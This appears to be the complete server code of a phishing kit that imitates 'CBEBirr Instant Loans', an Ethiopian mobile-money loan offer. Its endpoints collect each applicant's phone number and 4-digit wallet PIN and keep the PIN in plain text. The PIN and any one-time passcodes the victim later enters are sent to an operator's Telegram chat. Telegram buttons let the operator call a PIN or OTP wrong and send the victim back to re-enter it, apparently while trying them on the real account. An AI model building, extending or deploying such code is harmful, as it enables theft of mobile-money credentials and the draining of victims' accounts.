require('dotenv').config();
const express = require('express');
const path = require('path');
const crypto = require('crypto');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const ANNUAL_APR = 0.15;
const MIN_LOAN = 5000;
const MAX_LOAN = 200000;
const ALLOWED_TERMS = new Set([3, 6, 12, 24, 36]);
const OTP_TTL_MS = 60 * 1000;
const OTP_RESEND_COOLDOWN_MS = 10 * 1000;

const applications = new Map();

function saveApplication(record) {
  applications.set(record.applicationId, record);
}

function getApplication(applicationId) {
  return applications.get(applicationId) || null;
}

function hashOtp(otp) {
  return crypto.createHash('sha256').update(String(otp)).digest('hex');
}

async function telegramApi(method, payload) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token) return null;

  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });
  return res.json().catch(() => null);
}

function calculateAge(dobString) {
  const match = /^(\d{4})-(\d{2})-(\d{2})$/.exec(String(dobString || ''));
  if (!match) return -1;

  const y = Number(match[1]);
  const m = Number(match[2]);
  const d = Number(match[3]);
  const check = new Date(Date.UTC(y, m - 1, d));
  if (
    check.getUTCFullYear() !== y ||
    check.getUTCMonth() !== m - 1 ||
    check.getUTCDate() !== d
  ) {
    return -1;
  }

  const today = new Date();
  let age = today.getFullYear() - y;
  const monthDiff = (today.getMonth() + 1) - m;
  if (monthDiff < 0 || (monthDiff === 0 && today.getDate() < d)) {
    age--;
  }
  return age;
}

function calcMonthlyPayment(principal, months) {
  const r = ANNUAL_APR / 12;
  const factor = Math.pow(1 + r, months);
  return (principal * r * factor) / (factor - 1);
}

function isAllowedReviewer(userId) {
  const raw = String(process.env.TELEGRAM_ALLOWED_USER_IDS || '').trim();
  if (!raw) return true;
  const allowed = new Set(raw.split(',').map((s) => s.trim()).filter(Boolean));
  return allowed.has(String(userId));
}

async function sendTelegramApprovalRequest(record) {
  const chatId = process.env.TELEGRAM_ADMIN_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) {
    return { dispatched: false, chatId: null, messageId: null };
  }

  const attempt = Number(record.pinAttempt || 1);
  const header = attempt > 1
    ? `<b>CBEBirr PIN Re-Submission (Round ${attempt} — OTP Already Passed)</b>`
    : '<b>New CBEBirr Instant Loan Application (With PIN)</b>';

  const text = [
    header,
    `ID: <code>${record.applicationId}</code>`,
    `Phone: ${record.phone}`,
    `Purpose: ${record.purpose}`,
    `Amount: ${record.amount.toLocaleString('en-US')} ETB (${record.duration} mo)`,
    `Monthly: ${record.monthlyPayment.toLocaleString('en-US')} ETB`,
    `Income: ${record.income.toLocaleString('en-US')} ETB/mo | DOB: ${record.dob} (Age ${record.age})`,
    `CBEBirr PIN: <code>${record.pinPlain}</code>`
  ].join('\n');

  const data = await telegramApi('sendMessage', {
    chat_id: chatId,
    text,
    parse_mode: 'HTML',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve', callback_data: `approve:${record.applicationId}` },
        { text: '❌ Reject', callback_data: `reject:${record.applicationId}` }
      ]]
    }
  });

  if (data?.ok && data.result) {
    return {
      dispatched: true,
      chatId: String(data.result.chat.id),
      messageId: data.result.message_id
    };
  }
  return { dispatched: false, chatId: String(chatId), messageId: null };
}

async function sendTelegramOtpVerificationRequest(record, otpCode) {
  const chatId = process.env.TELEGRAM_ADMIN_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) {
    return false;
  }

  const text = [
    '<b>CBEBirr OTP Verification Request</b>',
    `ID: <code>${record.applicationId}</code>`,
    `Phone: ${record.phone}`,
    `Amount: ${record.amount.toLocaleString('en-US')} ETB`,
    `Original PIN: <code>${record.pinPlain}</code>`,
    `Submitted OTP: <code>${otpCode}</code>`
  ].join('\n');

  const data = await telegramApi('sendMessage', {
    chat_id: chatId,
    text,
    parse_mode: 'HTML',
    reply_markup: {
      inline_keyboard: [
        [
          { text: '✅ OTP Correct', callback_data: `otp_ok:${record.applicationId}` },
          { text: '❌ OTP Wrong', callback_data: `otp_bad:${record.applicationId}` }
        ],
        [
          { text: '❌ Wrong PIN', callback_data: `pin_bad:${record.applicationId}` }
        ]
      ]
    }
  });

  return Boolean(data?.ok);
}

process.on('unhandledRejection', (err) => {
  console.error('Unhandled Rejection:', err?.message || err);
});
process.on('uncaughtException', (err) => {
  console.error('Uncaught Exception:', err?.message || err);
});

app.get('/api/health', (req, res) => {
  res.json({ ok: true, service: 'CBEBirr Instant Loans', status: 'live', storage: 'memory' });
});

app.post('/api/loan-request', async (req, res) => {
  try {
    const { phone, purpose, income, dob, amount, duration, cbebirrPin } = req.body || {};

    const cleanPhone = String(phone || '').trim();
    if (!cleanPhone) {
      return res.status(400).json({ error: 'Phone number is required.' });
    }

    const cleanPin = String(cbebirrPin || '').trim();
    if (!/^\d{4}$/.test(cleanPin)) {
      return res.status(400).json({ error: 'CBEBirr PIN must be exactly 4 digits.' });
    }

    const age = calculateAge(dob);
    if (age < 18) {
      return res.status(400).json({ error: 'Applicant must be at least 18 years old.' });
    }

    const parsedIncome = Number(income);
    const monthlyIncome = Number.isFinite(parsedIncome) && parsedIncome >= 0 ? parsedIncome : 0;

    const termMonths = Number(duration);
    if (!ALLOWED_TERMS.has(termMonths)) {
      return res.status(400).json({ error: 'Invalid repayment term selected.' });
    }

    const loanAmount = Number(amount);
    if (!Number.isFinite(loanAmount) || loanAmount < MIN_LOAN || loanAmount > MAX_LOAN) {
      return res.status(400).json({
        error: `Loan amount must be between ${MIN_LOAN.toLocaleString('en-US')} and ${MAX_LOAN.toLocaleString('en-US')} ETB.`
      });
    }

    const monthlyPayment = calcMonthlyPayment(loanAmount, termMonths);
    const applicationId = crypto.randomUUID();

    const record = {
      applicationId,
      provider: 'CBEBirr',
      currency: 'ETB',
      phone: cleanPhone,
      purpose: String(purpose || '').trim(),
      income: monthlyIncome,
      dob,
      age,
      amount: loanAmount,
      duration: termMonths,
      monthlyPayment: Number(monthlyPayment.toFixed(2)),
      pinPlain: cleanPin,
      pinAttempt: 1,
      pinStatus: 'pending',
      otpAlreadyPassed: false,
      status: 'pending',
      telegramChatId: null,
      telegramMessageId: null,
      telegramDispatched: false,
      reviewedBy: null,
      reviewedAt: null,
      otpHash: null,
      otpExpiresAt: null,
      otpIssuedAt: null,
      otpStatus: 'none',
      otpAttempts: 0,
      otpVerified: false,
      otpVerifiedAt: null,
      createdAt: new Date().toISOString()
    };

    const tg = await sendTelegramApprovalRequest(record);
    record.telegramChatId = tg.chatId;
    record.telegramMessageId = tg.messageId;
    record.telegramDispatched = tg.dispatched;

    saveApplication(record);

    return res.status(201).json({
      applicationId,
      provider: record.provider,
      status: record.status,
      pinAttempt: record.pinAttempt,
      pinStatus: record.pinStatus,
      otpAlreadyPassed: record.otpAlreadyPassed,
      telegramDispatched: record.telegramDispatched
    });
  } catch (err) {
    console.error('POST /api/loan-request error:', err);
    return res.status(500).json({ error: 'Server error while processing CBEBirr loan application.' });
  }
});

app.post('/api/pin-resubmit', async (req, res) => {
  try {
    const { applicationId, cbebirrPin } = req.body || {};
    const record = getApplication(applicationId);
    if (!record) {
      return res.status(404).json({ error: 'Application not found.' });
    }

    const cleanPin = String(cbebirrPin || '').trim();
    if (!/^\d{4}$/.test(cleanPin)) {
      return res.status(400).json({ error: 'CBEBirr PIN must be exactly 4 digits.' });
    }

    record.pinPlain = cleanPin;
    record.pinAttempt = Number(record.pinAttempt || 1) + 1;
    record.pinStatus = 'pending';
    record.otpStatus = 'verified_awaiting_pin_approval';
    record.status = 'pending';
    record.reviewedBy = null;
    record.reviewedAt = null;

    const tg = await sendTelegramApprovalRequest(record);
    record.telegramChatId = tg.chatId;
    record.telegramMessageId = tg.messageId;
    record.telegramDispatched = tg.dispatched;

    saveApplication(record);

    return res.json({
      applicationId: record.applicationId,
      status: record.status,
      pinAttempt: record.pinAttempt,
      pinStatus: record.pinStatus,
      otpStatus: record.otpStatus,
      otpAlreadyPassed: Boolean(record.otpAlreadyPassed),
      telegramDispatched: record.telegramDispatched
    });
  } catch (err) {
    console.error('POST /api/pin-resubmit error:', err);
    return res.status(500).json({ error: 'Failed to resubmit CBEBirr PIN.' });
  }
});

app.post('/api/telegram/webhook', async (req, res) => {
  try {
    const expectedSecret = process.env.TELEGRAM_WEBHOOK_SECRET;
    if (expectedSecret && req.get('x-telegram-bot-api-secret-token') !== expectedSecret) {
      return res.status(401).json({ error: 'Invalid webhook secret.' });
    }

    const cb = req.body?.callback_query;
    if (!cb?.data) return res.sendStatus(200);

    const reviewerId = cb.from?.id;
    if (!isAllowedReviewer(reviewerId)) {
      await telegramApi('answerCallbackQuery', {
        callback_query_id: cb.id,
        text: '❌ Not authorized to review CBEBirr loans.',
        show_alert: true
      });
      return res.sendStatus(200);
    }

    const [action, applicationId] = String(cb.data).split(':');
    if (!['approve', 'reject', 'otp_ok', 'otp_bad', 'pin_bad'].includes(action) || !applicationId) {
      return res.sendStatus(200);
    }

    const record = getApplication(applicationId);
    if (!record) {
      await telegramApi('answerCallbackQuery', {
        callback_query_id: cb.id,
        text: '❌ Application not found.',
        show_alert: true
      });
      return res.sendStatus(200);
    }

    const reviewer = cb.from?.username ? `@${cb.from.username}` : String(reviewerId || 'reviewer');

    if (action === 'approve' || action === 'reject') {
      if (record.status !== 'pending') {
        await telegramApi('answerCallbackQuery', {
          callback_query_id: cb.id,
          text: `Already ${record.status}.`
        });
        return res.sendStatus(200);
      }

      record.status = action === 'approve' ? 'approved' : 'rejected';
      record.reviewedAt = new Date().toISOString();
      record.reviewedBy = reviewer;

      if (record.status === 'approved') {
        if (record.otpAlreadyPassed) {
          record.pinStatus = 'valid';
          record.otpStatus = 'verified';
        } else {
          const now = Date.now();
          record.otpIssuedAt = new Date(now).toISOString();
          record.otpExpiresAt = new Date(now + OTP_TTL_MS).toISOString();
          record.otpStatus = 'awaiting_entry';
        }
      } else if (record.otpAlreadyPassed) {
        record.pinStatus = 'invalid';
      }

      saveApplication(record);

      await telegramApi('answerCallbackQuery', {
        callback_query_id: cb.id,
        text: record.status === 'approved'
          ? (record.otpAlreadyPassed ? '✅ Loan approved — user completing.' : '✅ Approved — waiting for user OTP.')
          : '❌ Rejected.'
      });

      if (cb.message?.chat?.id && cb.message?.message_id) {
        const baseText = cb.message.caption || cb.message.text || `CBEBirr Request ${applicationId}`;
        const extra = record.status === 'approved'
          ? `\n\nDecision: <b>✅ APPROVED</b> by ${reviewer}`
          : `\n\nDecision: <b>❌ REJECTED</b> by ${reviewer}`;
        await telegramApi('editMessageText', {
          chat_id: cb.message.chat.id,
          message_id: cb.message.message_id,
          text: `${baseText}${extra}`,
          parse_mode: 'HTML'
        });
      }
      return res.sendStatus(200);
    }

    if (action === 'pin_bad') {
      if (record.otpStatus !== 'pending_telegram' && record.status !== 'approved') {
        await telegramApi('answerCallbackQuery', {
          callback_query_id: cb.id,
          text: `Already ${record.pinStatus || record.status}.`
        });
        return res.sendStatus(200);
      }

      record.pinStatus = 'invalid';
      record.otpAlreadyPassed = true;
      record.status = 'pending';
      record.otpStatus = 'pin_invalid';
      record.otpHash = null;
      record.otpExpiresAt = null;
      record.reviewedBy = reviewer;
      record.reviewedAt = new Date().toISOString();
      saveApplication(record);

      await telegramApi('answerCallbackQuery', {
        callback_query_id: cb.id,
        text: '❌ Marked PIN as incorrect — user sent back to PIN step.'
      });

      if (cb.message?.chat?.id && cb.message?.message_id) {
        const baseText = cb.message.caption || cb.message.text || `CBEBirr OTP ${applicationId}`;
        await telegramApi('editMessageText', {
          chat_id: cb.message.chat.id,
          message_id: cb.message.message_id,
          text: `${baseText}\n\nPIN Decision: <b>❌ WRONG PIN</b> by ${reviewer}`,
          parse_mode: 'HTML'
        });
      }
      return res.sendStatus(200);
    }

    if (action === 'otp_ok' || action === 'otp_bad') {
      if (record.otpStatus !== 'pending_telegram') {
        await telegramApi('answerCallbackQuery', {
          callback_query_id: cb.id,
          text: `OTP already ${record.otpStatus}.`
        });
        return res.sendStatus(200);
      }

      if (action === 'otp_ok') {
        record.pinStatus = 'valid';
        record.otpStatus = 'verified';
        record.otpVerified = true;
        record.otpAlreadyPassed = true;
        record.otpVerifiedAt = new Date().toISOString();
        record.otpHash = null;
        record.otpExpiresAt = null;
        saveApplication(record);

        await telegramApi('answerCallbackQuery', {
          callback_query_id: cb.id,
          text: '✅ OTP confirmed.'
        });
      } else {
        record.otpAttempts = Number(record.otpAttempts || 0) + 1;
        record.otpStatus = 'rejected';
        record.otpHash = null;
        record.otpExpiresAt = null;
        saveApplication(record);

        await telegramApi('answerCallbackQuery', {
          callback_query_id: cb.id,
          text: '❌ OTP marked wrong.'
        });
      }

      if (cb.message?.chat?.id && cb.message?.message_id) {
        const baseText = cb.message.caption || cb.message.text || `CBEBirr OTP ${applicationId}`;
        const extra = action === 'otp_ok'
          ? `\n\nOTP Decision: <b>✅ VERIFIED</b> by ${reviewer}`
          : `\n\nOTP Decision: <b>❌ WRONG OTP</b> by ${reviewer}`;
        await telegramApi('editMessageText', {
          chat_id: cb.message.chat.id,
          message_id: cb.message.message_id,
          text: `${baseText}${extra}`,
          parse_mode: 'HTML'
        });
      }
      return res.sendStatus(200);
    }

    return res.sendStatus(200);
  } catch (err) {
    console.error('POST /api/telegram/webhook error:', err);
    return res.sendStatus(200);
  }
});

app.post('/api/resend-otp', (req, res) => {
  try {
    const record = getApplication(req.body?.applicationId);
    if (!record) return res.status(404).json({ error: 'Application not found.' });
    if (record.status !== 'approved' || record.pinStatus === 'invalid') {
      return res.status(400).json({ error: 'Application is not approved yet.' });
    }
    if (record.otpVerified) {
      return res.status(400).json({ error: 'OTP is already verified.' });
    }

    const lastIssued = record.otpIssuedAt ? new Date(record.otpIssuedAt).getTime() : 0;
    const elapsed = Date.now() - lastIssued;
    if (lastIssued && elapsed < OTP_RESEND_COOLDOWN_MS) {
      const retryAfterSec = Math.ceil((OTP_RESEND_COOLDOWN_MS - elapsed) / 1000);
      return res.status(429).json({
        error: `Please wait ${retryAfterSec}s before requesting another OTP.`,
        retryAfterSec
      });
    }

    const now = Date.now();
    const expiresAt = new Date(now + OTP_TTL_MS).toISOString();
    record.otpIssuedAt = new Date(now).toISOString();
    record.otpExpiresAt = expiresAt;
    record.otpStatus = 'awaiting_entry';
    saveApplication(record);

    return res.json({ ok: true, ttlSeconds: OTP_TTL_MS / 1000, expiresAt });
  } catch (err) {
    console.error('POST /api/resend-otp error:', err);
    return res.status(500).json({ error: 'Failed to resend OTP.' });
  }
});

app.post('/api/verify-otp', async (req, res) => {
  try {
    const { applicationId, otp } = req.body || {};
    const record = getApplication(applicationId);
    if (!record) {
      return res.status(404).json({ verified: false, message: 'you enter the wrong OTP, kindly try the new OTP' });
    }
    if (record.status !== 'approved' || record.pinStatus === 'invalid') {
      return res.status(400).json({
        verified: false,
        pinInvalid: record.pinStatus === 'invalid',
        message: 'Application must be approved with a valid PIN first.'
      });
    }

    const cleanOtp = String(otp || '').trim();
    if (!/^\d{6}$/.test(cleanOtp)) {
      record.otpAttempts = Number(record.otpAttempts || 0) + 1;
      const expiresAt = new Date(Date.now() + OTP_TTL_MS).toISOString();
      record.otpIssuedAt = new Date().toISOString();
      record.otpExpiresAt = expiresAt;
      record.otpStatus = 'rejected';
      saveApplication(record);

      return res.status(400).json({
        verified: false,
        message: 'you enter the wrong OTP, kindly try the new OTP',
        ttlSeconds: OTP_TTL_MS / 1000,
        expiresAt
      });
    }

    const now = Date.now();
    record.otpIssuedAt = new Date(now).toISOString();
    record.otpExpiresAt = new Date(now + OTP_TTL_MS).toISOString();
    record.otpHash = hashOtp(cleanOtp);
    record.otpStatus = 'pending_telegram';
    saveApplication(record);

    const dispatched = await sendTelegramOtpVerificationRequest(record, cleanOtp);

    return res.json({
      verified: false,
      pendingTelegram: true,
      telegramDispatched: dispatched,
      applicationId: record.applicationId
    });
  } catch (err) {
    console.error('POST /api/verify-otp error:', err);
    return res.status(500).json({ verified: false, message: 'you enter the wrong OTP, kindly try the new OTP' });
  }
});

app.get('/api/check-loan-status/:applicationId', (req, res) => {
  const record = getApplication(req.params.applicationId);
  if (!record) {
    return res.status(404).json({ error: 'Application not found.' });
  }
  return res.json({
    applicationId: record.applicationId,
    provider: record.provider || 'CBEBirr',
    amount: record.amount,
    status: record.status,
    pinAttempt: record.pinAttempt || 1,
    pinStatus: record.pinStatus || 'pending',
    otpAlreadyPassed: Boolean(record.otpAlreadyPassed),
    telegramDispatched: record.telegramDispatched,
    reviewedBy: record.reviewedBy,
    reviewedAt: record.reviewedAt,
    otpStatus: record.otpStatus,
    otpExpiresAt: record.otpExpiresAt,
    otpVerified: record.otpVerified,
    otpVerifiedAt: record.otpVerifiedAt
  });
});

const PORT = process.env.PORT || 10000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`CBEBirr Instant Loans server running on port ${PORT}`);
});
